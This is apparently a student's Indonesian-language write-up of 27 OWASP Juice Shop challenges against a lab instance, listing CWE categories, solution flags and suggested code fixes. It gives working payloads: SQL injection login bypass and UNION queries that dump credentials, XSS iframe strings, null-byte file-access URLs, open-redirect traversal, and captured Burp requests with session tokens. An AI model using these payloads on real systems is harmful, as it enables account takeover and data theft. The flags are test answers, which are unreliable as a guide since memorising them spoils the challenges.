## 1. login admin ⭐⭐

kategori : Injection | Owasp A03:2021 Injection
cwe : CWE-89
flag : aba30c792d9ab54003bd40e36dc45877fe715c7d

input email dengan string " ' OR 1=1 --  ", password bebas, berhasil login admin.

perbaikan di tingkat kode : lakukan parameterized query. misal



```

input_user = "O'Connor' OR 1=1 --"

conn = sqlite3.connect(":memory:")
cursor = conn.cursor()
query_aman = "SELECT * FROM users WHERE username = ?
cursor.execute(query_aman, (input_user,))

```

![alt text](bukti/1-login-admin.png)


## 2. score board ⭐

kategori : Miscellaneous 
cwe : (tidak ada, hanya fitur juice shop, intended use )
flag : 4ce8fe578d4b555ce7da728af8dc7d3abbd95868

halaman score board yang dapat diakses bebas pada 

http://10.34.100.121:3011/#/score-board


perbaikan di tingkat kode : tidak ada, hanya fitur juice shop, intended use

![alt text](bukti/2-score-board.png)


## 3. DOM XSS ⭐

kategori : XSS | Owasp A03:2021 Injection
cwe : CWE-79
flag : 8e13edb95667107cd5a06ca28245ded3c7fee98e 

berhasil melakukan dom xss dengan melakukan injeksi di search bar

perbaikan di tingkat kode : jangan trust input user, lakukan sanitizing otomatis dari angular


```
// Before (vulnerable)
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
<span [innerHTML]="searchValue"></span>


// After (fixed)
this.searchValue = queryParam
<span>{{ searchValue }}</span>
```

![alt text](bukti/3-dom-xss.png)


## 4. User Credentials ⭐⭐⭐⭐

kategori : Injection | Owasp A03:2021 Injection
cwe : CWE-89
flag : c52cfc562fec69801358cfa23beb19954fef6bb2

mendapatkan list usercredentials dengan menggunakan sql union berikut

http://10.34.100.121:3011/rest/products/search?q=x'))
UNION SELECT id, email, password, '4','5','6','7','8','9' FROM Users--

schemanya didesain seperti itu karena ada 9 column hasil query product, oleh karena itu dilakukan select sampai 9

perbaikan di tingkat kode : gunakan parameterized query pada endpoint, sehingga input user sebagai data, bukan bagian perintah sql misal

```
models.sequelize.query(
  `SELECT * FROM Products WHERE ((name LIKE :q OR description LIKE :q) AND deletedAt IS NULL) ORDER BY name`,
  { replacements: { q: `%${criteria}%` } }
)
```


![alt text](bukti/4-user-credentials.png)


## 5. privacy policy ⭐    

kategori : Miscellaneous
cwe : (tidak ada, hanya fitur juice shop, intended use )
flag : f25b844d7254387625b767410d5d04160aff14f4

buka halaman privacy policy

![alt text](bukti/5-privacy-policy.png)


## 6. error handling ⭐

kategori : Security Misconfiguration | Owasp A05:2021 Security Misconfiguration 
cwe : CWE-209
flag : 3a1d4894ecdf0825567be2ae74c8158bc7444009

menggunakan ' sebagai email akan merusak sistem auth dan akan error di console

perbaikan:
error backend dikirim mentah ke user, hal ini tidak benar secara konsep, sehibga seharusnya dibuat eror generik, misal:

```
app.use((err, req, res, next) => {
  console.error(err)  // detail hanya di log server
  res.status(500).json({ error: 'Terjadi kesalahan, silakan coba lagi.' })
})
```

![alt text](bukti/6-error-handling.png)



## 7. Confidential Document ⭐

kategori : Sensitive Data Exposure | Owasp A01:2021 Broken Access Control
cwe : CWE-552
flag : 24e046fe0e6cb3cb64e12d581467cab506f27315


akses acquisitions.md di folder /ftp dari juice shop  

perbaikan: 


```
// Rentan (server.ts): folder /ftp dibuka ke publik dengan directory listing
app.use('/ftp', serveIndexMiddleware, serveIndex('ftp', { icons: true }))

// Aman: hapus listing dan route publik ke folder tsb,
// atau pasang autentikasi/otorisasi sebelum melayani file
app.use('/ftp', isAuthorized(), express.static('ftp'))
```

![alt text](bukti/7-confidential-document.png)


## 8. Admin Section ⭐⭐

kategori : Broken Access Control | Owasp A01:2021 Broken Access Control
cwe : CWE-862
flag :  a2e6b5cef19350a19550d92427234998920a5d8c


buka halaman #/administration setelah login admin melalui sql injection. 

perbaikan : karena masalah bersumber dari user yang bisa login sembarangan, perkuat sistem login, tutup vulnerability sql injection pada login, dan admin pakai pass sulit


![alt text](bukti/8-admin-section.png)


## 9.  zero stars ⭐

kategori : Improper Input Validation | Owasp A03:2021  Injection
cwe : CWE-20
flag : 29605bb1185224f1bed0838a725691ed6542bb69

akses /contact dengan burp suite, nyalakan intercept, kirim rating bebas, edit di burp suite menjadi 0

perbaikan di tingkat kode : validasi rating di server, harus bilangan bulat 1-5

```js
const rating = Number(req.body.rating)
if (!Number.isInteger(rating) || rating < 1 || rating > 5) {
  return res.status(400).json({ error: 'rating harus 1-5' })
}
```


![alt text](bukti/9-zero-stars.png)


## 10. Five-Star Feedback ⭐⭐

kategori : Broken Access Control | Owasp A01:2021 Broken Access Control
cwe : CWE-862
flag : 829a29971a7cf7889b8b5ddb7d695adb8983067f

hapus rating 5 star di /#/administration

perbaikan di tingkat kode : cek otorisasi saat hapus feedback, hanya pemilik atau admin

```js
app.delete('/api/Feedback/:id', ensureAuthenticated(), async (req, res) => {
  const fb = await Feedback.findByPk(req.params.id)
  if (fb.userId !== req.user.id && req.user.role !== 'admin') {
    return res.status(403).json({ error: 'forbidden' })
  }
  await fb.destroy()
})
```




![alt text](bukti/10-five-star-feedback.png)

## 11. View Basket ⭐⭐

kategori : Broken Access Control | Owasp A01:2021 Broken Access Control
cwe : CWE-639
flag : f88e4b2f6aff0cd0049e8d43a2886beb207ba4ef

buka halaman basket di burp suite, intercept, dan ubah dari 

/rest/basket/1 ke /rest/basket/2

perbaikan di tingkat kode : validasi kepemilikan basket sebelum ditampilkan (cegah IDOR)

```js
app.get('/rest/basket/:id', ensureAuthenticated(), async (req, res) => {
  const basket = await Basket.findByPk(req.params.id)
  if (!basket || basket.userId !== req.user.id) {
    return res.status(403).json({ error: 'forbidden' })
  }
  res.json(basket)
})
```


![alt text](bukti/11-view-basket.png)


## 12. Forgotten Sales Backup ⭐⭐⭐⭐

kategori : Sensitive Data Exposure  | Owasp A02:2021 Cryptographic Failures
cwe : CWE-626
flag : 0720aa523e3a22d2bfeed1820a0a42c79b7dcbba

download melalui ftp dengan taktik null byte yaitu %2500 dan tambahkan .pdf di akhir agar sistem ftp allow

perbaikan di tingkat kode : tolak null byte (%00) pada path dan batasi file yang boleh diakses dengan whitelist ekstensi


```js
if (decodeURIComponent(req.path).includes('\0')) {
  return res.status(400).end()
}
```

file backup (.bak, .sql) jangan di-serve dari folder publik


![alt text](bukti/12-forgotten-sales-backup.png)




## 13. Poison Null Byte ⭐⭐⭐⭐

kategori : Improper Input Validation | Owasp A03:2021  Injection
cwe : CWE-626
flag : c7fd28612b337c2ac795808b6910abb486e20dbe

menggunakan null byte %2500 untuk akses coupons_2013.md.bak, cara untuk kerjakan nomor 12

perbaikan : sama dengan 12. Forgotten Sales Backup, tolak null byte pada path dan whitelist ekstensi file yang boleh diakses


![alt text](bukti/13-poison-null-byte.png)

## 14. Client-side XSS Protection ⭐⭐⭐

kategori : XSS | Owasp A03:2021 Injection
cwe : CWE-79
flag : 61ff4022486775d6510dc4b7c54bc335f9efe4cd

masukan <iframe src=\"javascript:alert(`xss`)\"> pada bagian email di saat register yang di intercept burp suite 


perbaikan di tingkat kode : validasi dan sanitasi input di server saat register, jangan hanya di client

```js
const email = validator.normalizeEmail(req.body.email)
if (!validator.isEmail(email)) {
  return res.status(400).json({ error: 'email tidak valid' })
}
email = sanitizeHtml(email)
```


![alt text](bukti/14-client-side-xss-protection.png)


## 15. API-only XSS ⭐⭐⭐

kategori : XSS | Owasp A03:2021 Injection
cwe : CWE-79
flag : bd0359ffe1b6045b0072b5296db68f9cb253c002

 buat http request dengan isi berikut

```
PUT /api/Products/8 HTTP/1.1
Host: http://10.34.100.121:3011/
Content-Type: application/json;charset=utf-8
Content-Length: 276
Connection: close

{"description":"<iframe src=\"javascript:alert(`xss`)\">O-Saft is an easy to use tool ..."}
```

di burp suite, dan kirim


perbaikan di tingkat kode : sanitasi semua konten user (description produk) di server sebelum disimpan, jangan andalkan sanitasi client

```js
const sanitizeHtml = require('sanitize-html')
req.body.description = sanitizeHtml(req.body.description, { allowedTags: [] })
```

![alt text](bukti/15-api-only-xss.png)


## 16. Deprecated Interface ⭐⭐

kategori : Security Misconfiguration  | Owasp A05:2021 Security Misconfiguration 
cwe : CWE-749
flag : f547aac0a6e8194ac7463b726b020ad96d268f3e


buka halaman complaints, masukan file xml tapi tambahkan .zip di ujung, intercept di burp suite, edit file name jadi .xml.

perbaikan di tingkat kode : hapus endpoint upload lama yang tidak terpakai, dan validasi tipe file di server

```js
app.use('/api/Feedback/file-mode/:id', ensureAuthenticated(), (req, res, next) => {
  if (!['application/xml', 'text/plain'].includes(req.file.mimetype)) {
    return res.status(415).json({ error: 'tipe file tidak diizinkan' })
  }
  next()
})
```


![alt text](bukti/16-deprecated-interface.png)

## 17. Bonus Payload ⭐

kategori :  XSS | Owasp A03:2021 Injection
cwe : CWE-79
flag : 5bee5c71e6462b044e2110ca9a915e7f11810161

masukan payload xss dom berikut

```html
<iframe width="100%" height="166" scrolling="no" frameborder="no" allow="autoplay" src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&color=%23ff5500&auto_play=true&hide_related=false&show_comments=true&show_user=true&show_reposts=false&show_teaser=true"></iframe> 
```

perbaikan di tingkat kode : escape konten feedback saat dirender dan pasang CSP yang membatasi domain iframe

```
<span>{{ feedback.comment }}</span>  <!-- jangan [innerHTML] --> 


Content-Security-Policy: frame-src 'self' https://w.soundcloud.com

```




![alt text](bukti/17-bonus-payload.png)

## 18. Password Strength ⭐⭐

kategori : Broken Authentication | Owasp A07:2021 Identification and Authentication Failures
cwe : CWE-521
flag : 8afd6a9fc98bf3719b4de90f72b7b1880e89d281

gunakan online md5 cracker untuk dapat common password dari akun admin. dengan hash didapat dari teknik sql union di nomor 4


perbaikan di tingkat kode : hash password dengan algoritma kuat (bukan md5) dan terapkan password policy

```js
const hash = await bcrypt.hash(password, 12)  // bukan md5
```

![alt text](bukti/18-password-strength.png)

## 19. Login Jim ⭐⭐⭐

kategori : Injection | Owasp A03:2021 Injection
cwe : CWE-521
flag : eb58e4f1e0bcc076f6a7c0768a51aa8f0ba1ee98

lakukan hal yang sama dengan password admin (18. Password Strength) , md5 hash cracker

perbaikan : sama dengan 18. Password Strength, hash password dengan bcrypt dan wajibkan password kuat


![alt text](bukti/19-login-jim.png)

## 20. Christmas Special ⭐⭐⭐⭐

kategori : Injection | Owasp A03:2021 Injection
cwe : CWE-89
flag : 94f01dd0ab5ecbcf3a0bfb719df6f6b943fe82ab


dengan union sql berikut

http://10.34.100.121:3011/rest/products/search?q=x'))
UNION ALL SELECT id,name,description,price,NULL,NULL,NULL,NULL,NULL from products--

dapat produk christmas special , dengan id 10, buat http reqnya dengan burp suite( intercept penambahan objek random, lalu edit di burp suite menjadi 10)


```
POST /api/BasketItems/ HTTP/1.1
Host: 10.34.100.121:3011
Content-Length: 44
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6InJjPVwiamF2YXNjcmlwdDphbGVydChgeHNzYClcIj4uIiwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsInBhc3N3b3JkIjoiMDE5MjAyM2E3YmJkNzMyNTA1MTZmMDY5ZGYxOGI1MDAiLCJyb2xlIjoiYWRtaW4iLCJkZWx1eGVUb2tlbiI6IiIsImxhc3RMb2dpbklwIjoiMTAuMjAxLjcxLjg5IiwicHJvZmlsZUltYWdlIjoiPGlmcmFtZSBzcmM9XCJqYXZhc2NyaXB0OmFsZXJ0KGB4c3NgKVwiPi4iLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6MzY6MTkuNDg2ICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6NDU6MDIuNzA1ICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6MSwiaWF0IjoxNzkyMDQ0NDgxfQ.ivYmOOkBvsGDRjoeyGxezgBjQ1aYai2s6jllaVYkJBWPpwwWoxAr6aZZoBP95WqOW8PYaBkl4RYpNuOfB5ju4TejDFy-rMV0oGtqSJi3YQg8JLWmaZ_8kOAmXkOn7YfbjOOT_RYPDVVCfKsVMSosJhj8VXe3LY_LRwYlW5Lmgns
Accept-Language: en-US,en;q=0.9
Accept: application/json, text/plain, */*
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36
Origin: http://10.34.100.121:3011
Referer: http://10.34.100.121:3011/
Accept-Encoding: gzip, deflate, br
Cookie: language=en; cookieconsent_status=dismiss; token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6InJjPVwiamF2YXNjcmlwdDphbGVydChgeHNzYClcIj4uIiwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsInBhc3N3b3JkIjoiMDE5MjAyM2E3YmJkNzMyNTA1MTZmMDY5ZGYxOGI1MDAiLCJyb2xlIjoiYWRtaW4iLCJkZWx1eGVUb2tlbiI6IiIsImxhc3RMb2dpbklwIjoiMTAuMjAxLjcxLjg5IiwicHJvZmlsZUltYWdlIjoiPGlmcmFtZSBzcmM9XCJqYXZhc2NyaXB0OmFsZXJ0KGB4c3NgKVwiPi4iLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6MzY6MTkuNDg2ICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6NDU6MDIuNzA1ICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6MSwiaWF0IjoxNzkyMDQ0NDgxfQ.ivYmOOkBvsGDRjoeyGxezgBjQ1aYai2s6jllaVYkJBWPpwwWoxAr6aZZoBP95WqOW8PYaBkl4RYpNuOfB5ju4TejDFy-rMV0oGtqSJi3YQg8JLWmaZ_8kOAmXkOn7YfbjOOT_RYPDVVCfKsVMSosJhj8VXe3LY_LRwYlW5Lmgns
Connection: keep-alive

{"ProductId":10,"BasketId":"1","quantity":1}
```

perbaikan di tingkat kode : gunakan parameterized query (seperti 4. User Credentials) dan validasi produk di server saat add to basket

```js
const product = await Product.findByPk(req.body.ProductId)
if (!product) return res.status(404).json({ error: 'produk tidak ditemukan' })
```

![alt text](bukti/20-christmas-special.png)


## 21. Mass Dispel ⭐

kategori : Miscellaneous
cwe : CWE-602
flag : 84b3e3a5627895ab59d893c3ca3432cfb0c57427

tekan shift sambil klik x di notif challenge agar menghapus semua notification sekaligus

perbaikan : tidak ada, hanya fitur juice shop (intended use), notifikasi hanya state di client sehingga tidak berdampak pada data server

![alt text](bukti/21-mass-dispel.png)


## 22. Misplaced IaC Files ⭐⭐

kategori : Miscellaneous
cwe : CWE-552
flag : e642d0e159946884d001dc8d8150e287d40abab5

buka halaman /infrastructure yang tidak dikunci, common name. di halaman /infrastructure ambil file docker-compose.

perbaikan : sama dengan 7. Confidential Document, pindahkan file infrastruktur (docker-compose) dari folder publik atau beri autentikasi sebelum bisa diakses

![alt text](bukti/22-Misplaced-IaC-Files.png)

## 23. Easter Egg ⭐⭐⭐⭐

kategori : Broken Access Control | Owasp A01:2021 Broken Access Control
cwe : CWE-626
flag : a64ec7c23cc4b8eff24e6794f175bae789eac8f4

Lakukan trik null byte (seperti 12. Forgotten Sales Backup ) untuk mendapatkan file eastere.gg di /ftp/eastere.gg

yaitu

http://10.34.100.121:3011/ftp/eastere.gg%2500.md


perbaikan : sama dengan 12. Forgotten Sales Backup, tolak null byte pada path dan batasi akses folder /ftp dengan whitelist ekstensi

![alt text](bukti/23-Easter-Egg.png)

## 24. Payback Time ⭐⭐⭐

kategori : Improper Input Validation | Owasp A03:2021  Injection
cwe : CWE-20
flag : a25349748be1bca72e9f8209843f272aa4a5f53c


lakukan penambahan item ke basket di halaman searc, tpai lakukan intercept, dan ubah quantity jadi negatif pada api/basketitems/{basketid}

payload:

```
PUT /api/BasketItems/12 HTTP/1.1
Host: 10.34.100.121:3011
Content-Length: 14
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6InJjPVwiamF2YXNjcmlwdDphbGVydChgeHNzYClcIj4uIiwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsInBhc3N3b3JkIjoiMDE5MjAyM2E3YmJkNzMyNTA1MTZmMDY5ZGYxOGI1MDAiLCJyb2xlIjoiYWRtaW4iLCJkZWx1eGVUb2tlbiI6IiIsImxhc3RMb2dpbklwIjoiMTAuMjAxLjcxLjg5IiwicHJvZmlsZUltYWdlIjoiPGlmcmFtZSBzcmM9XCJqYXZhc2NyaXB0OmFsZXJ0KGB4c3NgKVwiPi4iLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6MzY6MTkuNDg2ICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6NDU6MDIuNzA1ICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6MSwiaWF0IjoxNzkyMDQ0NDgxfQ.ivYmOOkBvsGDRjoeyGxezgBjQ1aYai2s6jllaVYkJBWPpwwWoxAr6aZZoBP95WqOW8PYaBkl4RYpNuOfB5ju4TejDFy-rMV0oGtqSJi3YQg8JLWmaZ_8kOAmXkOn7YfbjOOT_RYPDVVCfKsVMSosJhj8VXe3LY_LRwYlW5Lmgns
Accept-Language: en-US,en;q=0.9
Accept: application/json, text/plain, */*
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36
Origin: http://10.34.100.121:3011
Referer: http://10.34.100.121:3011/
Accept-Encoding: gzip, deflate, br
Cookie: language=en; cookieconsent_status=dismiss; token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6InJjPVwiamF2YXNjcmlwdDphbGVydChgeHNzYClcIj4uIiwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsInBhc3N3b3JkIjoiMDE5MjAyM2E3YmJkNzMyNTA1MTZmMDY5ZGYxOGI1MDAiLCJyb2xlIjoiYWRtaW4iLCJkZWx1eGVUb2tlbiI6IiIsImxhc3RMb2dpbklwIjoiMTAuMjAxLjcxLjg5IiwicHJvZmlsZUltYWdlIjoiPGlmcmFtZSBzcmM9XCJqYXZhc2NyaXB0OmFsZXJ0KGB4c3NgKVwiPi4iLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6MzY6MTkuNDg2ICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMTAtMTUgMDU6NDU6MDIuNzA1ICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6MSwiaWF0IjoxNzkyMDQ0NDgxfQ.ivYmOOkBvsGDRjoeyGxezgBjQ1aYai2s6jllaVYkJBWPpwwWoxAr6aZZoBP95WqOW8PYaBkl4RYpNuOfB5ju4TejDFy-rMV0oGtqSJi3YQg8JLWmaZ_8kOAmXkOn7YfbjOOT_RYPDVVCfKsVMSosJhj8VXe3LY_LRwYlW5Lmgns; continueCode=Bax0aXuRcWuptOcaIlCnSyuLCqqhPOTWpt5jT31F8rUexhqzFjkhw3TvLGeR
Connection: keep-alive

{"quantity":-10000}
```

perbaikan di tingkat kode : validasi quantity harus bilangan bulat positif di server

```js
const qty = Number(req.body.quantity)
if (!Number.isInteger(qty) || qty < 1) {
  return res.status(400).json({ error: 'quantity tidak valid' })
}
```

![alt text](bukti/24-Payback-Time.png)


## 25. Forgotten Developer Backup ⭐⭐⭐⭐


kategori : Sensitive Data Exposure | A01:2021 – Broken Access Control
cwe : CWE-626
flag : 6d4c1540c5a285e09c9cf884570847befa5e4bf1


akses pada 
```http://10.34.100.121:3011/ftp/package.json.bak%2500.md```

reuse teknik null byte yaitu %2500 dan akhiran .md

perbaikan : sama dengan 12. Forgotten Sales Backup, tolak null byte dan jangan expose file backup (.bak) ke folder publik

![alt text](bukti/25-Forgotten-Developer-Backup.png)


## 26. Cross-Site Imaging ⭐⭐⭐⭐⭐

kategori : Security Misconfiguration | Owasp A05:2021 Security Misconfiguration 
cwe : CWE-22
flag : fcec41bdc6091f99c65b0410912d3231dbd16762


masukan payload berikut sebagai url

``` 
http://10.34.100.121:3011/#/deluxe-membership?testDecal=..%2F..%2F..%2Fredirect%3Fto%3Dhttps%3A%2F%2Fcataas.com%2Fcat%3Fx%3Dhttps%3A%2F%2Fgithub.com%2Fjuice-shop%2Fjuice-shop
```


hal ini dapat terjadi karena ada parameter testDecal yang terbuka, lalu gunakan .. sebagai escape karena terlihat recourcenya di assets/public/images dan bisa di path traversal. lalu kita redirect ke website kucing, dengan param github juice shop karena di allow, sehingga website cat tidak di blokir, url tadi di masukan , di decode menjadi:

```../../../redirect?to=https://cataas.com/cat?x=https://github.com/juice-shop/juice-shop ```

perbaikan di tingkat kode : normalisasi path parameter testDecal dan blok path traversal ke luar folder assets

```js
const target = path.normalize(req.query.testDecal)
if (target.startsWith('..') || path.isAbsolute(target)) {
  return res.status(400).end()
}
```

![alt text](bukti\26-Cross-Site-Imaging.png)


## 27. Allowlist Bypass ⭐⭐⭐⭐

kategori : Unvalidated Redirects | A01:2021 – Broken Access Control
cwe : CWE-601
flag : f858dad772a09f98330ce895875a4aa62ca9a065


sebagai bagian dari mengerjakan  26. Cross-Site Imaging ⭐⭐⭐⭐⭐

intinya ada pada ketika website github dari owasp juice shop masuk whitelist, kita gunakan sebagai arguman dari website kucing (yang sebenarnya tidak boleh) sehingga karena webiste kucing memiliki bagian yang di whitelist, maka bisa terbypass.

perbaikan di tingkat kode : validasi redirect dengan mencocokkan hostname secara persis (exact match), bukan substring

```js
const allowed = ['github.com', 'localhost']
const host = new URL(req.query.to).hostname
if (!allowed.includes(host)) {
  return res.status(400).json({ error: 'redirect tidak diizinkan' })
}
```

![alt text](bukti/27-Allowlist-Bypass.png)


## Deklarasi Penggunaan AI.

ai dgunakan disini untuk membuat perbaikan tingkat kode, bagian kodenya.